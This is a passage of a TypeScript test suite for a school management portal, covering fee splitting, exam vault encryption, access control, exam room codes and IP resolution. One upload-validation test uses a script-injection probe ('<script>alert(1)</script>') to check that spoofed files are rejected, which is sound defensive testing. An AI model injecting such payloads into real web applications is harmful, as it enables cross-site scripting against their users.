    assert.equal(sixHours.error, undefined);
    assert.equal(sixHours.expiresAt, new Date(fixedNow + 6 * 3_600_000).toISOString());
    assert.equal(isSchoolNoticeExpired({ expiresAt: sixHours.expiresAt }, fixedNow + 5 * 3_600_000), false);
    assert.equal(isSchoolNoticeExpired({ expiresAt: sixHours.expiresAt }, fixedNow + 7 * 3_600_000), true);
    assert.equal(formatRemainingBroadcastTime(sixHours.expiresAt, fixedNow), "6h 0m left");
    assert.equal(formatRemainingBroadcastTime(sixHours.expiresAt, fixedNow + 7 * 3_600_000), "Expired");

    const pastCustom = computeBroadcastExpiry("custom", new Date(fixedNow - 60_000).toISOString(), fixedNow);
    assert.equal(Boolean(pastCustom.error), true, "Custom expiry in the past must be rejected");

    const manual = computeBroadcastExpiry("none", undefined, fixedNow);
    assert.equal(manual.expiresAt, null);
    assert.equal(formatRemainingBroadcastTime(manual.expiresAt, fixedNow), "No auto-expiry");

    const merged = mergeSchoolNoticeAuditEvents([
      {
        Action: "SCHOOL_NOTICE_DELETED",
        EntityID: "default-notice-3",
        NewValue: { deleted: true },
        CreatedAt: new Date(fixedNow + 3000),
      },
      {
        Action: "SCHOOL_NOTICE_PUBLISHED",
        EntityID: "custom-1",
        NewValue: {
          title: "Updated Exam Hall Notice",
          details: "Corrected room assignment",
          type: "Exam Timetable",
          eventDate: "2026-11-24",
          targetAudience: "All Students & Parents",
          expiresAt: sixHours.expiresAt,
        },
        CreatedAt: new Date(fixedNow + 2000),
      },
      {
        Action: "SCHOOL_NOTICE_PUBLISHED",
        EntityID: "custom-1",
        NewValue: {
          title: "Old Draft Typo",
          details: "Wrong room",
          type: "Exam Timetable",
        },
        CreatedAt: new Date(fixedNow + 1000),
      },
    ]);

    assert.equal(merged.some((n) => n.id === "default-notice-3"), false, "Deleted default notice stays hidden");
    const edited = merged.find((n) => n.id === "custom-1");
    assert.equal(edited?.title, "Updated Exam Hall Notice");
    assert.equal(edited?.details, "Corrected room assignment");
    passed++;
  }

  // 16. Strict Admin <-> Teacher Staff Messaging Access Control
  {
    assert.equal(isAuthorizedStaffCommRoleSet(["ADMIN"]), true);
    assert.equal(isAuthorizedStaffCommRoleSet(["PRINCIPAL"]), true);
    assert.equal(isAuthorizedStaffCommRoleSet(["TEACHER"]), true);
    assert.equal(isAuthorizedStaffCommRoleSet(["FORM_MASTER"]), true);
    assert.equal(isAuthorizedStaffCommRoleSet(["PARENT"]), false, "Parents must be blocked from Admin-Teacher Comms");
    assert.equal(isAuthorizedStaffCommRoleSet(["STUDENT"]), false, "Students must be blocked from Admin-Teacher Comms");
    assert.equal(classifyStaffContactGroup(["PRINCIPAL"]), "ADMINISTRATION");
    assert.equal(classifyStaffContactGroup(["FORM_MASTER"]), "TEACHERS");
    assert.equal(classifyStaffContactGroup(["PARENT"]), null);
    assert.equal(formatStaffRoleLabel("FORM_MASTER"), "Class Teacher");
    passed++;
  }

  // 17. ₦1,000 Gross Portal Fee (₦800 Provider / ₦200 School), Partial Instalments, Waivers, Gateway Bearer & Selective Reversals
  {
    const termInvoice = computeTermInvoiceTotals({
      tuitionKobo: BigInt(5_900_000), // ₦59,000
      leviesKobo: BigInt(0),
      isSchoolFeesWaived: false,
    });
    assert.equal(termInvoice.portalFeeKobo, GROSS_PORTAL_FEE_KOBO);
    assert.equal(termInvoice.portalProviderCapKobo, PROVIDER_PORTAL_SHARE_CAP_KOBO);
    assert.equal(termInvoice.portalSchoolCapKobo, SCHOOL_PORTAL_SHARE_CAP_KOBO);
    assert.equal(termInvoice.totalInvoiceKobo, BigInt(6_000_000)); // ₦60,000 total

    // Default gateway fee policy is SCHOOL_ABSORBS (₦0 surcharge)
    assert.equal(computePaystackConvenienceFeeKobo(BigInt(3_000_000), "SCHOOL_ABSORBS"), BigInt(0));
    assert.equal(computePaystackConvenienceFeeKobo(BigInt(3_000_000)), BigInt(0));

    // Partial Instalment Sequence: ₦500 -> ₦500 -> ₦30,000
    const p1 = allocateTermPaymentKobo({
      grossPrincipalPaidKobo: BigInt(50_000),
      targetPortalFeeKobo: GROSS_PORTAL_FEE_KOBO,
      alreadyAllocatedProviderKobo: BigInt(0),
      alreadyAllocatedSchoolPortalKobo: BigInt(0),
    });
    assert.equal(p1.providerShareKobo, BigInt(40_000)); // ₦400
    assert.equal(p1.schoolPortalShareKobo, BigInt(10_000)); // ₦100
    assert.equal(p1.schoolChargesShareKobo, BigInt(0));

    const p2 = allocateTermPaymentKobo({
      grossPrincipalPaidKobo: BigInt(50_000),
      targetPortalFeeKobo: GROSS_PORTAL_FEE_KOBO,
      alreadyAllocatedProviderKobo: p1.providerShareKobo,
      alreadyAllocatedSchoolPortalKobo: p1.schoolPortalShareKobo,
    });
    assert.equal(p2.providerShareKobo, BigInt(40_000)); // Cumulative Provider = ₦800
    assert.equal(p2.schoolPortalShareKobo, BigInt(10_000)); // Cumulative School Portal = ₦200
    assert.equal(p2.schoolChargesShareKobo, BigInt(0));
    assert.equal(p2.remainingPortalFeeAfterKobo, BigInt(0));

    const p3 = allocateTermPaymentKobo({
      grossPrincipalPaidKobo: BigInt(3_000_000), // ₦30,000
      targetPortalFeeKobo: GROSS_PORTAL_FEE_KOBO,
      alreadyAllocatedProviderKobo: p1.providerShareKobo + p2.providerShareKobo,
      alreadyAllocatedSchoolPortalKobo: p1.schoolPortalShareKobo + p2.schoolPortalShareKobo,
    });
    assert.equal(p3.providerShareKobo, BigInt(0));
    assert.equal(p3.schoolPortalShareKobo, BigInt(0));
    assert.equal(p3.schoolChargesShareNaira, 30000);

    // Large First Instalment (₦30,000) under optional PAYER_SURCHARGE
    const gw1 = computePaystackConvenienceFeeKobo(BigInt(3_000_000), "PAYER_SURCHARGE");
    assert(gw1 > BigInt(0), "Paystack convenience fee must be positive under PAYER_SURCHARGE");
    const largeFirst = allocateTermPaymentKobo({
      grossPrincipalPaidKobo: BigInt(3_000_000),
      targetPortalFeeKobo: GROSS_PORTAL_FEE_KOBO,
      alreadyAllocatedProviderKobo: BigInt(0),
      alreadyAllocatedSchoolPortalKobo: BigInt(0),
      gatewayFeeKobo: gw1,
    });
    assert.equal(largeFirst.providerShareNaira, 800);
    assert.equal(largeFirst.schoolPortalShareNaira, 200);
    assert.equal(largeFirst.schoolChargesShareNaira, 29000);
    assert.equal(largeFirst.schoolShareNaira, 29200);
    assert.equal(largeFirst.totalChargedKobo, BigInt(3_000_000) + gw1);

    // Paystack Subaccount Split: Main Account receives totalCharged - ₦800
    const split = computePaystackSubaccountSplitKobo({
      totalChargedKobo: largeFirst.totalChargedKobo,
      providerShareKobo: largeFirst.providerShareKobo,
    });
    assert.equal(split.expectedSubaccountShareKobo, BigInt(80_000));
    assert.equal(split.transactionChargeMainAccountKobo, largeFirst.schoolShareKobo + gw1);
    assert.equal(split.bearer, "account");

    // Scholarship tuition waiver keeps ₦1,000 Portal Fee; Hardship exemption waives all; 50% proration -> ₦500 (₦400/₦100)
    const waived = computeTermInvoiceTotals({
      tuitionKobo: BigInt(8_000_000),
      leviesKobo: BigInt(500_000),
      isSchoolFeesWaived: true,
    });
    assert.equal(waived.schoolSubtotalKobo, BigInt(0));
    assert.equal(waived.portalFeeKobo, GROSS_PORTAL_FEE_KOBO);

    const prorated = computeTermInvoiceTotals({
      tuitionKobo: BigInt(5_000_000),
      leviesKobo: BigInt(0),
      portalFeeProrationPct: 50,
    });
    assert.equal(prorated.portalFeeKobo, BigInt(50_000));
    assert.equal(prorated.portalProviderCapKobo, BigInt(40_000));
    assert.equal(prorated.portalSchoolCapKobo, BigInt(10_000));

    // Selective reversals: TUITION_ONLY vs FULL
    const revTuitionOnly = computeReversalAllocationKobo({
      scope: "TUITION_ONLY",
      creditedSchoolChargesKobo: largeFirst.schoolChargesShareKobo,
      creditedSchoolPortalKobo: largeFirst.schoolPortalShareKobo,
      creditedProviderKobo: largeFirst.providerShareKobo,
    });
    assert.equal(revTuitionOnly.providerShareKobo, BigInt(0));
    assert.equal(revTuitionOnly.schoolPortalShareKobo, BigInt(0));
    assert.equal(revTuitionOnly.schoolChargesShareKobo, -BigInt(2_900_000));

    const revFull = computeReversalAllocationKobo({
      scope: "FULL",
      creditedSchoolChargesKobo: largeFirst.schoolChargesShareKobo,
      creditedSchoolPortalKobo: largeFirst.schoolPortalShareKobo,
      creditedProviderKobo: largeFirst.providerShareKobo,
      gatewayFeeKobo: gw1,
    });
    assert.equal(revFull.providerShareKobo, -BigInt(80_000));
    assert.equal(revFull.schoolPortalShareKobo, -BigInt(20_000));
    assert.equal(revFull.schoolChargesShareKobo, -BigInt(2_900_000));
    assert.equal(revFull.schoolShareKobo, -BigInt(2_920_000));
    passed++;
  }

  // 18. Signed QR Student Verification Tokens & Private Receipt Magic Bytes
  {
    const id = "WOFS-STU-2026-000042";
    const sig = signStudentVerificationToken(id);
    assert.equal(sig.length, 22);
    assert.equal(verifyStudentVerificationToken(id, sig), true);
    assert.equal(verifyStudentVerificationToken("wofs-stu-2026-000042", sig), true);
    assert.equal(verifyStudentVerificationToken("WOFS-STU-2026-000043", sig), false);
    assert.equal(verifyStudentVerificationToken(id, ""), false);
    const url = buildSignedStudentVerifyUrl("https://portal.wofs.edu.ng/", id, sig);
    assert(url.includes("?sig="));

    // Confirm real PNG/JPEG/PDF binary headers accepted and spoofed HTML rejected
    assert.equal(
      validateReceiptBinary(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), "image/png").valid,
      true
    );
    assert.equal(
      validateReceiptBinary(Buffer.from("<!DOCTYPE html><script>alert(1)</script>"), "image/png").valid,
      false
    );
    passed++;
  }

  // 19. Exam Strict Mode Confidentiality, PIN Verification, Windowing & Pool Isolation
  {
    assert.equal(getPracticePoolBankScope(), "OPEN_BANK");

    const pinHash = hashExamPin(" math2026 ");
    assert.equal(verifyExamPin("MATH2026", pinHash), true);
    assert.equal(verifyExamPin("wrongpin", pinHash), false);
    assert.equal(verifyExamPin("", pinHash), false);

    const now = new Date("2026-11-26T10:00:00.000Z");
    assert.equal(evaluateExamWindow({ status: "DRAFT" }, now).eligible, false);
    assert.equal(evaluateExamWindow({ status: "SCHEDULED" }, now).eligible, false);
    assert.equal(evaluateExamWindow({ status: "CLOSED" }, now).eligible, false);
    assert.equal(
      evaluateExamWindow(
        {
          status: "LIVE",
          startsAt: new Date("2026-11-26T09:00:00.000Z"),
          endsAt: new Date("2026-11-26T11:00:00.000Z"),
        },
        now
      ).eligible,
      true
    );
    assert.equal(
      evaluateExamWindow(
        { status: "LIVE", endsAt: new Date("2026-11-26T09:30:00.000Z") },
        now
      ).eligible,
      false
    );

    // Post-submit visibility: PRACTICE & MOCK always show review; EXAM strictly respects examiner flags
    assert.deepEqual(getExamPostSubmitVisibility("PRACTICE", null), {
      canSeeScore: true,
      canSeeAnswersAndAi: true,
    });
    assert.deepEqual(
      getExamPostSubmitVisibility("EXAM", { revealScoreAfterSubmit: false, answersReleased: false }),
      { canSeeScore: false, canSeeAnswersAndAi: false }
    );
    assert.deepEqual(
      getExamPostSubmitVisibility("EXAM", { revealScoreAfterSubmit: true, answersReleased: false }),
      { canSeeScore: true, canSeeAnswersAndAi: false }
    );
    assert.deepEqual(
      getExamPostSubmitVisibility("EXAM", { revealScoreAfterSubmit: false, answersReleased: true }),
      { canSeeScore: true, canSeeAnswersAndAi: true }
    );

    assert.equal(scaleCbtTenthsToComponent(850, 60), 51);
    assert.equal(scaleCbtTenthsToComponent(750, 40), 30);
    assert.equal(seededShuffle(["a", "b", "c", "d"], "seed-1").length, 4);
    passed++;
  }

  // 20. Exam Document Upload Binary Signatures & Handwritten/Text Question Extraction Parser
  {
    assert.equal(
      validateExamDocumentBinary(Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46]), "image/jpeg").valid,
      true
    );
    assert.equal(
      validateExamDocumentBinary(Buffer.from("%PDF-1.7\n..."), "application/pdf").valid,
      true
    );
    assert.equal(
      validateExamDocumentBinary(Buffer.from("%PDF-1.7\n..."), "image/png").valid,
      false
    );
    assert.equal(
      validateExamDocumentBinary(Buffer.alloc(MAX_EXAM_UPLOAD_BYTES + 1, 0xff), "image/jpeg").valid,
      false
    );

    const parsedQuestions = parseNumberedMcqText(
      `1. Which organelle produces ATP in eukaryotic cells?
A) Nucleus
B) Mitochondrion
C) Ribosome
D) Vacuole
Answer: B

2. Evaluate 2^3 + 4.
A) 10
B) 11
C) 12
D) 14`,
      "Cell Biology"
    );
    assert.equal(parsedQuestions.length, 2);
    assert.equal(parsedQuestions[0].correctKey, "b");
    assert.equal(parsedQuestions[0].answerConfidence, "EXPLICIT");
    assert.equal(parsedQuestions[1].answerConfidence, "NEEDS_REVIEW");

    const normalized = normalizeExtractedQuestions([
      {
        stem: "Duplicate stem sample?",
        optionA: "One",
        optionB: "Two",
        optionC: "Three",
        optionD: "Four",
        correctKey: "C",
        answerConfidence: "AI_INFERRED",
      },
      {
        stem: "Duplicate stem sample?",
        optionA: "One",
        optionB: "Two",
        optionC: "Three",
        optionD: "Four",
        correctKey: "C",
      },
    ]);
    assert.equal(normalized.length, 1);
    assert.equal(normalized[0].correctKey, "c");
    assert.equal(normalized[0].answerConfidence, "AI_INFERRED");
    passed++;
  }

  // =========================================================================
  // SUITE 21: Exam Question Vault AES-256-GCM Encryption & Plaintext Fallback
  // =========================================================================
  {
    const secretStem = "Calculate the derivative of f(x) = 3x^2 - 5x + 2 at x = 4.";
    const enc1 = encryptExamVaultString(secretStem);
    const enc2 = encryptExamVaultString(secretStem);
    assert.equal(enc1.startsWith("ev:v1:"), true);
    assert.notEqual(enc1, enc2); // unique random 12-byte IV per encryption
    assert.equal(enc1.includes("derivative"), false);
    assert.equal(encryptExamVaultString(enc1), enc1); // idempotent if already encrypted
    assert.equal(decryptExamVaultString(enc1), secretStem);

    // Tampered ciphertext / auth tag returns safe sentinel instead of throwing or leaking
    const tampered = enc1.slice(0, -4) + "0000";
    assert.equal(decryptExamVaultString(tampered), "[Encrypted Exam Content]");

    // Legacy unencrypted OPEN_BANK string passes through unchanged
    assert.equal(decryptExamVaultString("Legacy open question"), "Legacy open question");

    const encryptedOpts = encryptExamOptionsJson(
      [
        { key: "a", text: "19" },
        { key: "b", text: "24" },
        { key: "c", text: "14" },
        { key: "d", text: "29" },
      ],
      true
    );
    assert.equal(encryptedOpts[0].text.startsWith("ev:v1:"), true);
    const decryptedOpts = decryptExamOptionsJson(encryptedOpts);
    assert.deepEqual(
      decryptedOpts.map((o) => o.text),
      ["19", "24", "14", "29"]
    );

    const encAnswer = encryptExamVaultString("b");
    assert.equal(encAnswer.startsWith("ev:v1:"), true);
    assert.equal(decryptAnswerKeyValue(encAnswer), "b");
    assert.equal(decryptAnswerKeyValue("d"), "d");
    passed++;
  }

  // =========================================================================
  // SUITE 22: Subject-Bound Examination Room Codes & Window Enforcement
  // =========================================================================
  {
    const generated = generateSubjectExamRoomCode("biology");
    assert.equal(generated.plainCode.endsWith("-WOF"), true);
    assert.equal(generated.codePreview.includes("****"), true);
    assert.notEqual(generated.codePreview, generated.plainCode);

    const examId = "exam-ss2-bio-term1";
    const expectedHash = hashSubjectExamRoomCode(examId, "biology", generated.plainCode);
    const now = new Date("2026-11-26T09:00:00Z");

    // Valid code (even lowercase + whitespace) passes for bound exam & subject
    const ok = verifySubjectExamRoomCode({
      scheduledExamId: examId,
      subjectCode: "biology",
      candidateCode: `  ${generated.plainCode.toLowerCase()} `,
      expectedHash,
      isActive: true,
      activatesAt: new Date("2026-11-26T08:00:00Z"),
      expiresAt: new Date("2026-11-26T12:00:00Z"),
      now,
    });
    assert.equal(ok.valid, true);

    // Same code REJECTED for another exam ID or another subject
    const wrongExam = verifySubjectExamRoomCode({
      scheduledExamId: "exam-ss2-bio-term2",
      subjectCode: "biology",
      candidateCode: generated.plainCode,
      expectedHash,
      isActive: true,
      now,
    });
    assert.equal(wrongExam.valid, false);

    const wrongSubj = verifySubjectExamRoomCode({
      scheduledExamId: examId,
      subjectCode: "chemistry",
      candidateCode: generated.plainCode,
      expectedHash,
      isActive: true,
      now,
    });
    assert.equal(wrongSubj.valid, false);

    // Revoked or expired codes rejected even if code string matches
    assert.equal(
      verifySubjectExamRoomCode({
        scheduledExamId: examId,
        subjectCode: "biology",
        candidateCode: generated.plainCode,
        expectedHash,
        isActive: false,
        now,
      }).valid,
      false
    );
    assert.equal(
      verifySubjectExamRoomCode({
        scheduledExamId: examId,
        subjectCode: "biology",
        candidateCode: generated.plainCode,
        expectedHash,
        isActive: true,
        expiresAt: new Date("2026-11-26T08:30:00Z"),
        now,
      }).valid,
      false
    );
    passed++;
  }

  // =========================================================================
  // SUITE 23: Teacher Submission Timeline Immutability & Separation of Duties
  // =========================================================================
  {
    const tInitial = new Date("2026-11-25T07:42:00Z");
    const tResubmit = new Date("2026-11-25T11:15:00Z");

    const step1 = computeSubmissionTransition({
      currentStatus: "DRAFT",
      currentInitialSubmittedAt: null,
      currentRevisionNumber: 1,
      action: "SUBMIT",
      actorId: 101,
      teacherId: 101,
      questionCount: 25,
      now: tInitial,
    });
    assert.equal(step1.nextStatus, "SUBMITTED");
    assert.equal(step1.initialSubmittedAt?.toISOString(), tInitial.toISOString());
    assert.equal(step1.nextRevisionNumber, 1);
    assert.equal(step1.revisionActionLabel, "SUBMITTED");

    // Separation of Duties: Teacher 101 CANNOT review/approve own submission
    assert.throws(
      () =>
        computeSubmissionTransition({
          currentStatus: "SUBMITTED",
          currentInitialSubmittedAt: step1.initialSubmittedAt,
          currentRevisionNumber: step1.nextRevisionNumber,
          action: "APPROVE",
          actorId: 101,
          teacherId: 101,
          questionCount: 25,
        }),
      /SEPARATION_OF_DUTIES_VIOLATION/
    );

    // Exam Officer 205 requests revision, then Teacher 101 resubmits
    const step2 = computeSubmissionTransition({
      currentStatus: "SUBMITTED",
      currentInitialSubmittedAt: step1.initialSubmittedAt,
      currentRevisionNumber: step1.nextRevisionNumber,
      action: "REQUEST_REVISION",
      actorId: 205,
      teacherId: 101,
      questionCount: 25,
    });
    assert.equal(step2.nextStatus, "REVISION_REQUESTED");

    const step3 = computeSubmissionTransition({
      currentStatus: step2.nextStatus,
      currentInitialSubmittedAt: step2.initialSubmittedAt,
      currentRevisionNumber: step2.nextRevisionNumber,
      action: "SUBMIT",
      actorId: 101,
      teacherId: 101,
      questionCount: 30,
      now: tResubmit,
    });
    assert.equal(step3.nextStatus, "SUBMITTED");
    // Critical invariant: initialSubmittedAt MUST NEVER be overwritten on resubmission
    assert.equal(step3.initialSubmittedAt?.toISOString(), tInitial.toISOString());
    assert.equal(step3.nextRevisionNumber, 2);
    assert.equal(step3.revisionActionLabel, "RESUBMITTED");

    const step4 = computeSubmissionTransition({
      currentStatus: step3.nextStatus,
      currentInitialSubmittedAt: step3.initialSubmittedAt,
      currentRevisionNumber: step3.nextRevisionNumber,
      action: "APPROVE",
      actorId: 205,
      teacherId: 101,
      questionCount: 30,
    });
    assert.equal(step4.nextStatus, "APPROVED");
    assert.equal(step4.initialSubmittedAt?.toISOString(), tInitial.toISOString());
    passed++;
  }

  // =========================================================================
  // SUITE 24: Exam Vault Production Fail-Closed Secret & Invalid Transitions
  // =========================================================================
  {
    const prevEnv = { ...process.env };
    try {
      (process.env as Record<string, string | undefined>).NODE_ENV = "production";
      delete process.env.EXAM_VAULT_SECRET;
      delete process.env.TOTP_ENCRYPTION_KEY;
      delete process.env.NEXTAUTH_SECRET;
      delete process.env.AUTH_SECRET;

      assert.throws(
        () => encryptExamVaultString("Should fail closed in prod without vault secret"),
        /CRITICAL_SECURITY_ERROR/
      );
      assert.throws(
        () => hashSubjectExamRoomCode("ex-1", "biology", "BIO-123456-WOF"),
        /CRITICAL_SECURITY_ERROR/
      );
    } finally {
      process.env = prevEnv;
    }

    // State machine must reject empty packets or submitting an APPROVED packet again
    assert.throws(
      () =>
        computeSubmissionTransition({
          currentStatus: "DRAFT",
          currentInitialSubmittedAt: null,
          currentRevisionNumber: 1,
          action: "SUBMIT",
          actorId: 101,
          teacherId: 101,
          questionCount: 0,
        }),
      /Attach at least 1 question/
    );
    assert.throws(
      () =>
        computeSubmissionTransition({
          currentStatus: "APPROVED",
          currentInitialSubmittedAt: new Date(),
          currentRevisionNumber: 1,
          action: "SUBMIT",
          actorId: 101,
          teacherId: 101,
          questionCount: 10,
        }),
      /Cannot submit packet while status is APPROVED/
    );
    passed++;
  }

  // =========================================================================
  // SUITE 25: Delegated Exam Officer (MANAGE_CBT) & Separation from Regular Staff
  // =========================================================================
  {
    const delegatedOfficerCaps = resolveActorCapabilities(["MANAGE_CBT"], [], "Teacher");
    assert.equal(delegatedOfficerCaps.has("MANAGE_CBT"), true);
    assert.equal(delegatedOfficerCaps.has("APPROVE_PAYMENTS"), false);

    const regularTeacherCaps = resolveActorCapabilities([], [], "Teacher");
    assert.equal(regularTeacherCaps.has("MANAGE_CBT"), false);

    const bursarCaps = resolveActorCapabilities([], ["BURSAR"], "Teacher");
    assert.equal(bursarCaps.has("MANAGE_CBT"), false);
    assert.equal(bursarCaps.has("APPROVE_PAYMENTS"), true);

    const principalCaps = resolveActorCapabilities([], ["PRINCIPAL"], "Admin");
    assert.equal(principalCaps.has("MANAGE_CBT"), true);
    passed++;
  }

  // =========================================================================
  // SUITE 26: Upstash Redis REST Resolution & Stateless Fetch Transport
  // =========================================================================
  {
    assert.deepEqual(
      resolveUpstashRestConfig({
        KV_REST_API_URL: " https://example-kv.upstash.io/ ",
        KV_REST_API_TOKEN: " kv_tok_123 ",
      }),
      { url: "https://example-kv.upstash.io", token: "kv_tok_123" }
    );

    assert.deepEqual(
      resolveUpstashRestConfig({
        UPSTASH_REDIS_REST_URL: "https://primary.upstash.io/",
        UPSTASH_REDIS_REST_TOKEN: "up_tok_456",
        KV_REST_API_URL: "https://fallback.upstash.io/",
        KV_REST_API_TOKEN: "kv_tok_123",
      }),
      { url: "https://primary.upstash.io", token: "up_tok_456" }
    );

    assert.equal(resolveUpstashRestConfig({ KV_REST_API_URL: "https://only-url.upstash.io" }), null);

    const calls: Array<{ url: string; auth: string | null; body: unknown }> = [];
    const originalFetch = globalThis.fetch;
    globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const headers = (init?.headers || {}) as Record<string, string>;
      const parsedBody = JSON.parse(String(init?.body || "[]"));
      calls.push({
        url: String(input),
        auth: headers.Authorization || null,
        body: parsedBody,
      });

      const cmd = String(parsedBody[0] || "").toUpperCase();
      let result: unknown = "OK";
      if (cmd === "GET") result = parsedBody[1] === "missing" ? null : '{"cached":true}';
      else if (cmd === "INCR") result = 3;
      else if (cmd === "EXPIRE") result = 1;
      else if (cmd === "TTL") result = 58;
      else if (cmd === "DEL") result = 2;

      return new Response(JSON.stringify({ result }), {
        status: 200,
        headers: { "Content-Type": "application/json" },
      });
    }) as typeof fetch;

    try {
      const client = createUpstashRestClient("https://wofs.upstash.io/", "secret_token");
      assert.equal(await client.get("exam:1"), '{"cached":true}');
      assert.equal(await client.get("missing"), null);
      assert.equal(await client.set("k1", "v1", "ex", 45), "OK");
      assert.equal(await client.setex("k2", 95, "1"), "OK");
      assert.equal(await client.incr("rl:k"), 3);
      assert.equal(await client.expire("rl:k", 60), 1);
      assert.equal(await client.ttl("rl:k"), 58);
      assert.equal(await client.del("k1", "k2"), 2);
      assert.equal(await client.del(), 0);

      assert.equal(calls.length, 8);
      assert.equal(calls[0].url, "https://wofs.upstash.io");
      assert.equal(calls[0].auth, "Bearer secret_token");
      assert.deepEqual(calls[2].body, ["SET", "k1", "v1", "EX", 45]);
      assert.deepEqual(calls[3].body, ["SETEX", "k2", 95, "1"]);
      assert.deepEqual(calls[7].body, ["DEL", "k1", "k2"]);
    } finally {
      globalThis.fetch = originalFetch;
    }

    passed++;
  }

  // =========================================================================
  // SUITE 27: Official CBT Exam -> Terminal Gradebook Sync Planner
  // =========================================================================
  {
    // Cap enforcement per column (CA max 40, Exam max 60)
    assert.equal(normalizeTargetColumnWeight("ca", 60), 40);
    assert.equal(normalizeTargetColumnWeight("exam", 80), 60);
    assert.equal(normalizeTargetColumnWeight("exam", 40), 40);

    // OVERWRITE_MATCHED preserves sibling CA column & skips ABSENT/EXEMPT and missing attempts
    const overwritePlan = planStrictExamGradebookSync({
      targetColumn: "exam",
      maxWeight: 60,
      overwriteMode: "OVERWRITE_MATCHED",
      candidates: [
        { studentId: 1, scoreTenths: 850, existingCaScore: 32, existingExamScore: 10, existingStatus: "ENTERED" },
        { studentId: 2, scoreTenths: null, existingCaScore: 28, existingExamScore: null, existingStatus: "PENDING" },
        { studentId: 3, scoreTenths: 900, existingCaScore: 0, existingExamScore: 0, existingStatus: "ABSENT" },
        { studentId: 4, scoreTenths: 750, existingCaScore: 25, existingExamScore: null, existingStatus: "ENTERED" },
      ],
    });
    assert.equal(overwritePlan.updatedCount, 2);
    assert.equal(overwritePlan.absentOrExemptCount, 1);
    assert.deepEqual(overwritePlan.rows[0], {
      studentId: 1,
      attemptId: null,
      willUpdate: true,
      nextCaScore: 32, // Preserved sibling CA!
      nextExamScore: 51, // 85% of 60 = 51
      scaledScore: 51,
    });
    assert.equal(overwritePlan.rows[1].willUpdate, false);
    assert.equal(overwritePlan.rows[1].skipReason, "NO_ATTEMPT");
    assert.equal(overwritePlan.rows[2].willUpdate, false);
    assert.equal(overwritePlan.rows[2].skipReason, "EXEMPT_OR_ABSENT");
    assert.equal(overwritePlan.rows[3].nextExamScore, 45);

    // FILL_BLANKS_ONLY preserves non-zero existing ExamScore while filling 0/null rows
    const fillBlanksPlan = planStrictExamGradebookSync({
      targetColumn: "exam",
      maxWeight: 40,
      overwriteMode: "FILL_BLANKS_ONLY",
      candidates: [
        { studentId: 1, scoreTenths: 800, existingCaScore: 30, existingExamScore: 35, existingStatus: "ENTERED" },
        { studentId: 2, scoreTenths: 800, existingCaScore: 29, existingExamScore: null, existingStatus: "ENTERED" },
        { studentId: 3, scoreTenths: 500, existingCaScore: 24, existingExamScore: 0, existingStatus: "ENTERED" },
      ],
    });
    assert.equal(fillBlanksPlan.preservedCount, 1);
    assert.equal(fillBlanksPlan.updatedCount, 2);
    assert.equal(fillBlanksPlan.rows[0].willUpdate, false);
    assert.equal(fillBlanksPlan.rows[0].skipReason, "PRESERVED_EXISTING");
    assert.equal(fillBlanksPlan.rows[1].nextExamScore, 32);
    assert.equal(fillBlanksPlan.rows[2].nextExamScore, 20);
    passed++;
  }

  // =========================================================================
  // SUITE 28: Client IP Resolution Across Cloudflare Proxy & Vercel Edge
  // =========================================================================
  {
    const cfHeaders = new Headers({
      "cf-connecting-ip": "197.210.55.12",
      "x-forwarded-for": "10.0.0.5, 172.16.0.1",
    });
    assert.equal(extractClientIp(cfHeaders), "197.210.55.12");

    const vercelHeaders = new Headers({
      "x-vercel-forwarded-for": "102.89.32.10, 198.51.100.1",
      "cf-connecting-ip": "197.210.55.12",
    });
    assert.equal(extractClientIp(vercelHeaders), "102.89.32.10");

    const nextAuthBag = {
      "cf-connecting-ip": ["41.190.12.99"],
      "x-forwarded-for": "10.0.0.1",
    };
    assert.equal(extractClientIp(nextAuthBag), "41.190.12.99");
    assert.equal(extractClientIp(undefined, "127.0.0.1"), "127.0.0.1");
    passed++;
  }

  // =========================================================================
  // SUITE 29: Scheduled Exam Auto-Close Policy & Student Upcoming Exam Alerts
  // =========================================================================
  {
    const now = new Date("2026-11-27T10:00:00.000Z");
    assert.equal(
      shouldAutoCloseScheduledExam(
        { status: "LIVE", endsAt: new Date("2026-11-27T09:59:30.000Z") },
        now,
        15_000
      ),
      true
    );
    assert.equal(
      shouldAutoCloseScheduledExam(
        { status: "LIVE", endsAt: new Date("2026-11-27T09:59:55.000Z") },
        now,
        15_000
      ),
      false,
      "Exams inside 15s grace window must not close prematurely"
    );
    assert.equal(
      shouldAutoCloseScheduledExam(
        { status: "CLOSED", endsAt: new Date("2026-11-27T08:00:00.000Z") },
        now,
        15_000
      ),
      false
    );

    const upcomingSummary = summarizeUpcomingExamsForDashboard(
      [
        {
          id: "ex_upcoming",
          title: "Biology Paper 1",
          subjectCode: "biology",
          subjectName: "Biology",
          examType: "TERMINAL_EXAM",
          status: "SCHEDULED",
          questionCount: 40,
          durationMinutes: 45,
          startsAt: "2026-11-27T10:30:00.000Z",
          endsAt: "2026-11-27T12:00:00.000Z",
          feeEligible: true,
          myAttempt: null,
        },
        {
          id: "ex_live",
          title: "Mathematics CBT",
          subjectCode: "mathematics",
          subjectName: "Mathematics",
          examType: "TERMINAL_EXAM",
          status: "LIVE",
          questionCount: 40,
          durationMinutes: 60,
          startsAt: "2026-11-27T09:45:00.000Z",
          endsAt: "2026-11-27T11:30:00.000Z",
          feeEligible: true,
          myAttempt: null,
        },
        {
          id: "ex_closed",
          title: "English Old",
          subjectCode: "english",
          subjectName: "English Language",
          examType: "CA_TEST",
          status: "CLOSED",
          questionCount: 20,
          durationMinutes: 20,
          startsAt: "2026-11-26T09:00:00.000Z",
          endsAt: "2026-11-26T10:00:00.000Z",
          feeEligible: true,
          myAttempt: null,
        },
      ],
      now
    );

    assert.equal(upcomingSummary.length, 2);
    assert.equal(upcomingSummary[0].id, "ex_live");
    assert.equal(upcomingSummary[0].status, "LIVE_NOW");
    assert.equal(upcomingSummary[1].id, "ex_upcoming");
    assert.equal(upcomingSummary[1].status, "UPCOMING");
    assert.equal(upcomingSummary[1].startsInMinutes, 30);
    passed++;
  }

  // =========================================================================
  // SUITE 30: Email Plaintext Multipart & Production Deliverability Readiness
  // =========================================================================
  {
    const plain = htmlToPlainText(
      "<div><h2>Word of Faith</h2><p>Fee cleared &amp; verified.<br/>Amount: &#8358;10,000</p></div>"
    );
    assert.equal(plain.includes("<"), false);
